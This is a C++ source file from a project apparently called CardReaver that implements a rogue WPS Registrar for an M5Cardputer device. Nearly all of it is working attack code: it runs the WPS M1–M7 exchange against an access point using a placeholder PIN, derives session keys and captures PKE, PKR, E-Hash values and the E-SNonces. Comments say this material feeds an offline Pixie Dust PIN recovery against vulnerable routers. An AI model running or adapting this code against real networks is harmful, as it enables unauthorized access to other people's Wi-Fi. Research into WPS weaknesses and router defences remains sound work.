#include "cr/wps_native_registrar.h"

#include <cstring>

#include "cr/wps_commitment.h"
#include "cr/wps_session_wire.h"
#include "cr/wsc_wire.h"

namespace cr {
namespace {

uint16_t read_be16(const uint8_t* p) {
    return static_cast<uint16_t>((static_cast<uint16_t>(p[0]) << 8) | p[1]);
}

// Generic bounded TLV scan, same wire format as wps_message_codec's own
// parser. Returns the first attribute matching id; does not require any
// particular attribute order (WSC attributes are self-delimited by type/
// length, and this project's own codec likewise does not enforce order
// among non-Authenticator attributes).
bool find_attr(const uint8_t* data, size_t size, uint16_t id, WpsBytes& out) {
    size_t offset = 0;
    while (offset < size) {
        if (size - offset < 4) return false;
        const uint16_t type = read_be16(data + offset);
        const uint16_t length = read_be16(data + offset + 2);
        const size_t value_offset = offset + 4;
        if (static_cast<size_t>(length) > size - value_offset) return false;
        if (type == id) {
            out = WpsBytes(data + value_offset, length);
            return true;
        }
        offset = value_offset + length;
    }
    return false;
}

bool append_ascii(WpsBuffer& buffer, uint16_t type, const char* text) {
    return append_wps_tlv(buffer, type,
                          WpsBytes(reinterpret_cast<const uint8_t*>(text), std::strlen(text)));
}

}  // namespace

WpsNativeRegistrar::WpsNativeRegistrar(WpsNativeTransport& transport, HmacSha256Fn hmac,
                                       WpsDhGroup5Fn dh_group5, WpsMbedtlsRngFn rng,
                                       void* rng_context, WpsAesCbcFn aes_cbc)
    : transport_(transport), hmac_(hmac), dh_group5_(dh_group5), rng_(rng),
      rng_context_(rng_context), aes_cbc_(aes_cbc), session_(*this), peer_(),
      active_(false) {
    wps_clear(auth_key_, sizeof(auth_key_));
    wps_clear(key_wrap_key_, sizeof(key_wrap_key_));
    wps_clear(r_s1_, sizeof(r_s1_));
    wps_clear(r_s2_, sizeof(r_s2_));
}

WpsNativeRegistrar::~WpsNativeRegistrar() {
    cancel();
    clear_material();
}

void WpsNativeRegistrar::clear_material() {
    wps_clear(auth_key_, sizeof(auth_key_));
    wps_clear(key_wrap_key_, sizeof(key_wrap_key_));
    wps_clear(r_s1_, sizeof(r_s1_));
    wps_clear(r_s2_, sizeof(r_s2_));
}

WpsSessionState WpsNativeRegistrar::start(const Bssid& peer, uint32_t now_ms,
                                          uint32_t deadline_ms) {
    cancel();
    clear_material();
    capture_ = WpsNativeCapture{};
    transcript_.reset();
    peer_ = peer;
    active_ = true;
    const WpsSessionState started = session_.start(peer, true, now_ms, deadline_ms);
    if (started != WpsSessionState::AwaitAssociation) {
        active_ = false;
        return started;
    }
    // The caller's own transport already completed physical 802.11
    // association before calling start(); tell the FSM immediately.
    return session_.event(peer, WpsPeerEventKind::Associated, now_ms);
}

WpsSessionState WpsNativeRegistrar::receive(const Bssid& peer, const uint8_t* eapol,
                                            size_t size, uint32_t now_ms) {
    if (!active_ || peer != peer_) return session_.state();
    session_.tick(now_ms);
    const WpsSessionState current = session_.state();
    if (current != WpsSessionState::AwaitAssociation &&
        current != WpsSessionState::AwaitIdentity &&
        current != WpsSessionState::AwaitM1 && current != WpsSessionState::AwaitM3 &&
        current != WpsSessionState::AwaitM5 && current != WpsSessionState::AwaitM7) {
        active_ = false;
        return current;
    }

    WpsInboundEvent inbound;
    const WpsEventDecode decoded = decode_wps_registrar_event(eapol, size, inbound);
    if (decoded != WpsEventDecode::Ok) {
        if (decoded == WpsEventDecode::Ignored) return session_.state();
        active_ = false;
        return session_.event(peer, WpsPeerEventKind::Nack, now_ms);
    }

    if (inbound.kind == WpsPeerEventKind::M1) {
        WscFrame frame;
        if (decode_wsc_eapol(eapol, size, frame) != WscDecodeStatus::Ok ||
            frame.payload == nullptr || !handle_m1(frame.payload, frame.payload_size)) {
            active_ = false;
            return session_.event(peer, WpsPeerEventKind::Nack, now_ms);
        }
        return session_.event(peer, WpsPeerEventKind::M1, now_ms, inbound.eap_id);
    }

    if (inbound.kind == WpsPeerEventKind::M3) {
        WscFrame frame;
        if (decode_wsc_eapol(eapol, size, frame) != WscDecodeStatus::Ok ||
            frame.payload == nullptr || !handle_m3(frame.payload, frame.payload_size)) {
            active_ = false;
            return session_.event(peer, WpsPeerEventKind::Nack, now_ms);
        }
        // Continue to M4: see the class comment on why a guessed PIN half
        // here is safe (never validated by this class, and whether the far
        // side validates it is exactly the thing being tested).
        return session_.event(peer, WpsPeerEventKind::M3, now_ms, inbound.eap_id);
    }

    if (inbound.kind == WpsPeerEventKind::M5) {
        WscFrame frame;
        if (decode_wsc_eapol(eapol, size, frame) != WscDecodeStatus::Ok ||
            frame.payload == nullptr || !handle_m5(frame.payload, frame.payload_size)) {
            active_ = false;
            return session_.event(peer, WpsPeerEventKind::Nack, now_ms);
        }
        return session_.event(peer, WpsPeerEventKind::M5, now_ms, inbound.eap_id);
    }

    if (inbound.kind == WpsPeerEventKind::M7) {
        WscFrame frame;
        const bool ok = decode_wsc_eapol(eapol, size, frame) == WscDecodeStatus::Ok &&
            frame.payload != nullptr && handle_m7(frame.payload, frame.payload_size);
        // By design this orchestrator never builds M8 (see class comment:
        // its AP-settings/Credential content was not confirmed precisely
        // enough from hostap's registrar-mode source to implement without
        // guessing). Stop here either way; a successful M1+M3+M5+M7 already
        // gives cr::ClassicPinRecovery everything it needs.
        active_ = false;
        return ok ? cancel() : session_.event(peer, WpsPeerEventKind::Nack, now_ms);
    }

    return session_.event(peer, inbound.kind, now_ms, inbound.eap_id);
}

WpsSessionState WpsNativeRegistrar::tick(uint32_t now_ms) {
    if (!active_) return session_.state();
    return session_.tick(now_ms);
}

WpsSessionState WpsNativeRegistrar::cancel() {
    active_ = false;
    return session_.cancel();
}

WpsSessionState WpsNativeRegistrar::state() const { return session_.state(); }

bool WpsNativeRegistrar::command(const Bssid& peer, WpsSessionCommand command, uint8_t eap_id) {
    if (peer != peer_) return false;
    switch (command) {
        case WpsSessionCommand::Associate:
            return true;  // Physical association already done by the caller.
        case WpsSessionCommand::EapolStart:
            return send_eapol_start();
        case WpsSessionCommand::IdentityResponse:
            return send_identity_response(eap_id);
        case WpsSessionCommand::M2:
            return build_and_send_m2(eap_id);
        case WpsSessionCommand::M4:
            return build_and_send_m4(eap_id);
        case WpsSessionCommand::M6:
            return build_and_send_m6(eap_id);
        default:
            // M8/Ack: intentionally unimplemented (see class comment). This
            // orchestrator never feeds Done events into the session, so
            // these should never be requested; false is a safe fallback.
            return false;
    }
}

void WpsNativeRegistrar::close(const Bssid&, WpsSessionEnd) {
    active_ = false;
    // Deliberately does NOT clear auth_key_/key_wrap_key_ here: like
    // capture_, callers need to read auth_key() after a terminal state
    // (e.g. to feed the offline Pixie Dust path). Both are cleared at the
    // start of the next start() call, and in the destructor.
}

bool WpsNativeRegistrar::send_eapol_start() {
    static const uint8_t frame[4] = {2, 1, 0, 0};  // EAPOL-Start, zero-length body.
    return transport_.send_eapol(peer_, WpsBytes(frame, sizeof(frame)));
}

bool WpsNativeRegistrar::send_identity_response(uint8_t eap_id) {
    // "WFA-SimpleConfig-Enrollee-1-0" is the fixed EAP-layer identity string
    // used by the WSC-speaking side of an in-band EAP identity exchange; it
    // names the EAP peer role, not which WSC message-level role (Enrollee/
    // Registrar) follows.
    static const char kIdentity[] = "WFA-SimpleConfig-Enrollee-1-0";
    constexpr size_t kIdentityLen = sizeof(kIdentity) - 1;
    const uint16_t eap_len = static_cast<uint16_t>(5 + kIdentityLen);
    uint8_t frame[4 + 5 + kIdentityLen];
    frame[0] = 2; frame[1] = 0;
    frame[2] = static_cast<uint8_t>(eap_len >> 8); frame[3] = static_cast<uint8_t>(eap_len);
    frame[4] = 2; frame[5] = eap_id;
    frame[6] = static_cast<uint8_t>(eap_len >> 8); frame[7] = static_cast<uint8_t>(eap_len);
    frame[8] = 1;
    std::memcpy(frame + 9, kIdentity, kIdentityLen);
    return transport_.send_eapol(peer_, WpsBytes(frame, sizeof(frame)));
}

bool WpsNativeRegistrar::handle_m1(const uint8_t* payload, size_t size) {
    if (payload == nullptr || size == 0) return false;
    WpsBytes msg_type, enrollee_nonce, pke;
    if (!find_attr(payload, size, 0x1022, msg_type) || msg_type.size != 1 ||
        msg_type.data[0] != 0x04) return false;  // M1
    if (!find_attr(payload, size, 0x101a, enrollee_nonce) || enrollee_nonce.size != 16) return false;
    if (!find_attr(payload, size, 0x1032, pke) || pke.size != 192) return false;

    std::memcpy(capture_.enrollee_nonce, enrollee_nonce.data, 16);
    capture_.have_enrollee_nonce = true;
    std::memcpy(capture_.pke, pke.data, 192);
    capture_.have_pke = true;

    uint8_t dh_key[32];
    const bool dh_ok = dh_group5_ && dh_group5_(capture_.pke, rng_, rng_context_,
                                                capture_.pkr, dh_key);
    if (!dh_ok) {
        wps_clear(dh_key, sizeof(dh_key));
        return false;
    }
    capture_.have_pkr = true;

    if (!rng_ || rng_(rng_context_, capture_.registrar_nonce, sizeof(capture_.registrar_nonce)) != 0) {
        wps_clear(dh_key, sizeof(dh_key));
        return false;
    }
    capture_.have_registrar_nonce = true;

    // Enrollee's own 802.11 MAC address, per the WPS key-derivation input;
    // in this attack role the Enrollee is the AP, whose MAC equals its
    // BSSID, so no separate attribute lookup is needed for it.
    WpsKeys keys = {};
    const bool derived = hmac_ && derive_wps_keys(dh_key, capture_.enrollee_nonce, peer_.octets,
                                                  capture_.registrar_nonce, hmac_, keys);
    wps_clear(dh_key, sizeof(dh_key));
    if (!derived) {
        wps_clear(&keys, sizeof(keys));
        return false;
    }
    std::memcpy(auth_key_, keys.auth_key, sizeof(auth_key_));
    std::memcpy(key_wrap_key_, keys.key_wrap_key, sizeof(key_wrap_key_));
    wps_clear(&keys, sizeof(keys));

    if (!transcript_.begin(auth_key_, capture_.enrollee_nonce, capture_.registrar_nonce,
                           hmac_)) return false;
    // Seed the authenticator chain with M1 itself: M2's Authenticator covers
    // (M1 || M2-without-Authenticator), per wps_transcript.cpp's step 0->1.
    return transcript_.accept(WpsBytes(payload, size));
}

bool WpsNativeRegistrar::handle_m3(const uint8_t* payload, size_t size) {
    if (payload == nullptr || size == 0) return false;
    WpsBytes msg_type, registrar_nonce_echo, e_hash1, e_hash2;
    if (!find_attr(payload, size, 0x1022, msg_type) || msg_type.size != 1 ||
        msg_type.data[0] != 0x07) return false;  // M3
    if (!find_attr(payload, size, 0x1039, registrar_nonce_echo) ||
        registrar_nonce_echo.size != 16) return false;
    if (!find_attr(payload, size, 0x1014, e_hash1) || e_hash1.size != 32) return false;
    if (!find_attr(payload, size, 0x1015, e_hash2) || e_hash2.size != 32) return false;

    // transcript_.accept() independently re-checks the nonce echo and
    // verifies the Authenticator (HMAC over M2 || this message, keyed by
    // auth_key_) before this message is trusted at all; see
    // wps_transcript.cpp.
    if (!transcript_.accept(WpsBytes(payload, size))) return false;

    std::memcpy(capture_.e_hash1, e_hash1.data, 32);
    capture_.have_e_hash1 = true;
    std::memcpy(capture_.e_hash2, e_hash2.data, 32);
    capture_.have_e_hash2 = true;
    return true;
}

bool WpsNativeRegistrar::build_and_send_m2(uint8_t eap_id) {
    if (!capture_.have_pkr || !capture_.have_registrar_nonce || !capture_.have_enrollee_nonce)
        return false;

    WpsBuffer unsigned_msg = {};
    const uint8_t version = 0x10;  // WSC 1.0; the codec also accepts 0x20.
    const uint8_t msg_type = 0x05;  // M2
    const uint8_t auth_type_flags[2] = {0x00, 0x3b};   // OPEN|WPAPSK|WPA|WPA2|WPA2PSK
    const uint8_t encr_type_flags[2] = {0x00, 0x0d};   // NONE|TKIP|AES
    const uint8_t conn_type_flags[1] = {0x01};         // ESS
    const uint8_t config_methods[2] = {0x00, 0x04};    // Label
    const uint8_t rf_bands[1] = {0x01};                // 2.4 GHz
    const uint8_t assoc_state[2] = {0x00, 0x00};       // NotAssoc
    const uint8_t config_error[2] = {0x00, 0x00};      // NoError
    const uint8_t dev_password_id[2] = {0x00, 0x00};   // Default
    const uint8_t os_version[4] = {0x80, 0x00, 0x00, 0x01};  // MSB set per spec convention.
    const uint8_t primary_device_type[8] = {0x00, 0x01, 0x00, 0x50, 0xf2, 0x04, 0x00, 0x01};

    uint8_t uuid_r[16];
    if (!rng_ || rng_(rng_context_, uuid_r, sizeof(uuid_r)) != 0) return false;

    const bool built_attrs =
        append_wps_tlv(unsigned_msg, 0x104a, WpsBytes(&version, 1)) &&
        append_wps_tlv(unsigned_msg, 0x1022, WpsBytes(&msg_type, 1)) &&
        append_wps_tlv(unsigned_msg, 0x101a, WpsBytes(capture_.enrollee_nonce, 16)) &&
        append_wps_tlv(unsigned_msg, 0x1039, WpsBytes(capture_.registrar_nonce, 16)) &&
        append_wps_tlv(unsigned_msg, 0x1048, WpsBytes(uuid_r, sizeof(uuid_r))) &&
        append_wps_tlv(unsigned_msg, 0x1032, WpsBytes(capture_.pkr, sizeof(capture_.pkr))) &&
        append_wps_tlv(unsigned_msg, 0x1004, WpsBytes(auth_type_flags, 2)) &&
        append_wps_tlv(unsigned_msg, 0x1010, WpsBytes(encr_type_flags, 2)) &&
        append_wps_tlv(unsigned_msg, 0x100d, WpsBytes(conn_type_flags, 1)) &&
        append_wps_tlv(unsigned_msg, 0x1008, WpsBytes(config_methods, 2)) &&
        append_wps_tlv(unsigned_msg, 0x103c, WpsBytes(rf_bands, 1)) &&
        append_wps_tlv(unsigned_msg, 0x1002, WpsBytes(assoc_state, 2)) &&
        append_wps_tlv(unsigned_msg, 0x1009, WpsBytes(config_error, 2)) &&
        append_wps_tlv(unsigned_msg, 0x1012, WpsBytes(dev_password_id, 2)) &&
        append_wps_tlv(unsigned_msg, 0x102d, WpsBytes(os_version, 4)) &&
        append_wps_tlv(unsigned_msg, 0x1054, WpsBytes(primary_device_type, 8)) &&
        append_ascii(unsigned_msg, 0x1011, "CardReaver") &&
        append_ascii(unsigned_msg, 0x1021, "CardReaver project") &&
        append_ascii(unsigned_msg, 0x1023, "M5Cardputer-ADV") &&
        append_ascii(unsigned_msg, 0x1024, "native-registrar-lab") &&
        append_ascii(unsigned_msg, 0x1042, "000000000000");
    if (!built_attrs) {
        wps_clear(unsigned_msg.data, sizeof(unsigned_msg.data));
        return false;
    }

    WpsBuffer built = {};
    const bool composed = transcript_.build(WpsBytes(unsigned_msg.data, unsigned_msg.size), built);
    wps_clear(unsigned_msg.data, sizeof(unsigned_msg.data));
    if (!composed) {
        wps_clear(built.data, sizeof(built.data));
        return false;
    }

    uint8_t serialized[kMaxWpsMessageBytes + 32];
    size_t serialized_size = 0;
    const bool encoded = encode_wps_response(eap_id, WpsMessageType::M2,
        WpsBytes(built.data, built.size), serialized, sizeof(serialized), serialized_size);
    const bool sent = encoded &&
        transport_.send_eapol(peer_, WpsBytes(serialized, serialized_size));
    wps_clear(serialized, sizeof(serialized));
    wps_clear(built.data, sizeof(built.data));
    return sent;
}

bool WpsNativeRegistrar::extract_encrypted_snonce(const uint8_t* payload, size_t size,
                                                  uint16_t snonce_attr_id, uint8_t out[16]) {
    WpsBytes wrapped;
    if (!find_attr(payload, size, 0x1018, wrapped)) return false;  // ATTR_ENCR_SETTINGS

    WpsBuffer plain = {};
    const bool unwrapped = aes_cbc_ && unwrap_wps_settings(auth_key_, key_wrap_key_, wrapped,
                                                            hmac_, aes_cbc_, plain);
    if (!unwrapped) {
        wps_clear(plain.data, sizeof(plain.data));
        return false;
    }
    WpsBytes snonce;
    const bool found = find_attr(plain.data, plain.size, snonce_attr_id, snonce) &&
        snonce.size == 16;
    if (found) std::memcpy(out, snonce.data, 16);
    wps_clear(plain.data, sizeof(plain.data));
    return found;
}

bool WpsNativeRegistrar::handle_m5(const uint8_t* payload, size_t size) {
    if (payload == nullptr || size == 0) return false;
    WpsBytes msg_type;
    if (!find_attr(payload, size, 0x1022, msg_type) || msg_type.size != 1 ||
        msg_type.data[0] != 0x09) return false;  // M5
    // transcript_.accept() verifies the Authenticator (HMAC over M4 || this
    // message) before anything from this message is trusted.
    if (!transcript_.accept(WpsBytes(payload, size))) return false;
    if (!extract_encrypted_snonce(payload, size, 0x1016, capture_.e_snonce1)) return false;
    capture_.have_e_snonce1 = true;
    return true;
}

bool WpsNativeRegistrar::handle_m7(const uint8_t* payload, size_t size) {
    if (payload == nullptr || size == 0) return false;
    WpsBytes msg_type;
    if (!find_attr(payload, size, 0x1022, msg_type) || msg_type.size != 1 ||
        msg_type.data[0] != 0x0b) return false;  // M7
    if (!transcript_.accept(WpsBytes(payload, size))) return false;
    if (!extract_encrypted_snonce(payload, size, 0x1017, capture_.e_snonce2)) return false;
    capture_.have_e_snonce2 = true;
    return true;
}

bool WpsNativeRegistrar::build_and_send_m4(uint8_t eap_id) {
    if (!capture_.have_enrollee_nonce || !capture_.have_pke || !capture_.have_pkr) return false;

    // Fixed placeholder PIN-half guess -- never a search, and never
    // validated anywhere in this class's own logic. See the class comment
    // in wps_native_registrar.h for why an incorrect guess here does not
    // block the one capability this build actually relies on (a
    // vulnerable AP revealing E-SNonce1/E-SNonce2 regardless).
    static const uint8_t kPinFirstHalf[4] = {'0', '0', '0', '0'};
    static const uint8_t kPinSecondHalf[4] = {'0', '0', '0', '0'};
    uint8_t psk1[16], psk2[16];
    const bool psk_ok = hmac_ && wps_derive_psk_half(auth_key_, kPinFirstHalf, 4, hmac_, psk1) &&
        wps_derive_psk_half(auth_key_, kPinSecondHalf, 4, hmac_, psk2);
    if (!psk_ok) {
        wps_clear(psk1, sizeof(psk1));
        wps_clear(psk2, sizeof(psk2));
        return false;
    }

    if (!rng_ || rng_(rng_context_, r_s1_, sizeof(r_s1_)) != 0 ||
        rng_(rng_context_, r_s2_, sizeof(r_s2_)) != 0) {
        wps_clear(psk1, sizeof(psk1));
        wps_clear(psk2, sizeof(psk2));
        wps_clear(r_s1_, sizeof(r_s1_));
        wps_clear(r_s2_, sizeof(r_s2_));
        return false;
    }

    uint8_t r_hash1[32], r_hash2[32];
    const bool hashed = hmac_ &&
        wps_compute_commitment(auth_key_, r_s1_, psk1, capture_.pke, capture_.pkr, hmac_, r_hash1) &&
        wps_compute_commitment(auth_key_, r_s2_, psk2, capture_.pke, capture_.pkr, hmac_, r_hash2);
    wps_clear(psk1, sizeof(psk1));
    wps_clear(psk2, sizeof(psk2));
    if (!hashed) {
        wps_clear(r_s1_, sizeof(r_s1_));
        wps_clear(r_s2_, sizeof(r_s2_));
        return false;
    }

    WpsBuffer plain = {};  // R-SNonce1 only; matches hostap's wps_build_m4 plain buffer.
    if (!append_wps_tlv(plain, 0x103f, WpsBytes(r_s1_, sizeof(r_s1_)))) {  // ATTR_R_SNONCE1
        wps_clear(plain.data, sizeof(plain.data));
        return false;
    }
    uint8_t iv[16];
    if (!rng_ || rng_(rng_context_, iv, sizeof(iv)) != 0) {
        wps_clear(plain.data, sizeof(plain.data));
        return false;
    }
    WpsBuffer wrapped = {};
    const bool wrapped_ok = aes_cbc_ && wrap_wps_settings(auth_key_, key_wrap_key_, iv,
        WpsBytes(plain.data, plain.size), hmac_, aes_cbc_, wrapped);
    wps_clear(plain.data, sizeof(plain.data));
    if (!wrapped_ok) {
        wps_clear(wrapped.data, sizeof(wrapped.data));
        return false;
    }

    const uint8_t version = 0x10, msg_type = 0x08;  // M4
    WpsBuffer unsigned_msg = {};
    const bool built_attrs =
        append_wps_tlv(unsigned_msg, 0x104a, WpsBytes(&version, 1)) &&
        append_wps_tlv(unsigned_msg, 0x1022, WpsBytes(&msg_type, 1)) &&
        append_wps_tlv(unsigned_msg, 0x101a, WpsBytes(capture_.enrollee_nonce, 16)) &&
        append_wps_tlv(unsigned_msg, 0x103d, WpsBytes(r_hash1, sizeof(r_hash1))) &&  // ATTR_R_HASH1
        append_wps_tlv(unsigned_msg, 0x103e, WpsBytes(r_hash2, sizeof(r_hash2))) &&  // ATTR_R_HASH2
        append_wps_tlv(unsigned_msg, 0x1018, WpsBytes(wrapped.data, wrapped.size));  // ATTR_ENCR_SETTINGS
    wps_clear(wrapped.data, sizeof(wrapped.data));
    if (!built_attrs) {
        wps_clear(unsigned_msg.data, sizeof(unsigned_msg.data));
        return false;
    }

    WpsBuffer built = {};
    const bool composed = transcript_.build(WpsBytes(unsigned_msg.data, unsigned_msg.size), built);
    wps_clear(unsigned_msg.data, sizeof(unsigned_msg.data));
    if (!composed) {
        wps_clear(built.data, sizeof(built.data));
        return false;
    }

    uint8_t serialized[kMaxWpsMessageBytes + 32];
    size_t serialized_size = 0;
    const bool encoded = encode_wps_response(eap_id, WpsMessageType::M4,
        WpsBytes(built.data, built.size), serialized, sizeof(serialized), serialized_size);
    const bool sent = encoded &&
        transport_.send_eapol(peer_, WpsBytes(serialized, serialized_size));
    wps_clear(serialized, sizeof(serialized));
    wps_clear(built.data, sizeof(built.data));
    return sent;
}

bool WpsNativeRegistrar::build_and_send_m6(uint8_t eap_id) {
    if (!capture_.have_enrollee_nonce) return false;

    WpsBuffer plain = {};  // R-SNonce2 only, revealing the secret M4's R-Hash2 committed to.
    if (!append_wps_tlv(plain, 0x1040, WpsBytes(r_s2_, sizeof(r_s2_)))) {  // ATTR_R_SNONCE2
        wps_clear(plain.data, sizeof(plain.data));
        return false;
    }
    uint8_t iv[16];
    if (!rng_ || rng_(rng_context_, iv, sizeof(iv)) != 0) {
        wps_clear(plain.data, sizeof(plain.data));
        return false;
    }
    WpsBuffer wrapped = {};
    const bool wrapped_ok = aes_cbc_ && wrap_wps_settings(auth_key_, key_wrap_key_, iv,
        WpsBytes(plain.data, plain.size), hmac_, aes_cbc_, wrapped);
    wps_clear(plain.data, sizeof(plain.data));
    wps_clear(r_s2_, sizeof(r_s2_));  // Not needed again after this reveal.
    if (!wrapped_ok) {
        wps_clear(wrapped.data, sizeof(wrapped.data));
        return false;
    }

    const uint8_t version = 0x10, msg_type = 0x0a;  // M6
    WpsBuffer unsigned_msg = {};
    const bool built_attrs =
        append_wps_tlv(unsigned_msg, 0x104a, WpsBytes(&version, 1)) &&
        append_wps_tlv(unsigned_msg, 0x1022, WpsBytes(&msg_type, 1)) &&
        append_wps_tlv(unsigned_msg, 0x101a, WpsBytes(capture_.enrollee_nonce, 16)) &&
        append_wps_tlv(unsigned_msg, 0x1018, WpsBytes(wrapped.data, wrapped.size));  // ATTR_ENCR_SETTINGS
    wps_clear(wrapped.data, sizeof(wrapped.data));
    if (!built_attrs) {
        wps_clear(unsigned_msg.data, sizeof(unsigned_msg.data));
        return false;
    }

    WpsBuffer built = {};
    const bool composed = transcript_.build(WpsBytes(unsigned_msg.data, unsigned_msg.size), built);
    wps_clear(unsigned_msg.data, sizeof(unsigned_msg.data));
    if (!composed) {
        wps_clear(built.data, sizeof(built.data));
        return false;
    }

    uint8_t serialized[kMaxWpsMessageBytes + 32];
    size_t serialized_size = 0;
    const bool encoded = encode_wps_response(eap_id, WpsMessageType::M6,
        WpsBytes(built.data, built.size), serialized, sizeof(serialized), serialized_size);
    const bool sent = encoded &&
        transport_.send_eapol(peer_, WpsBytes(serialized, serialized_size));
    wps_clear(serialized, sizeof(serialized));
    wps_clear(built.data, sizeof(built.data));
    return sent;
}

}  // namespace cr
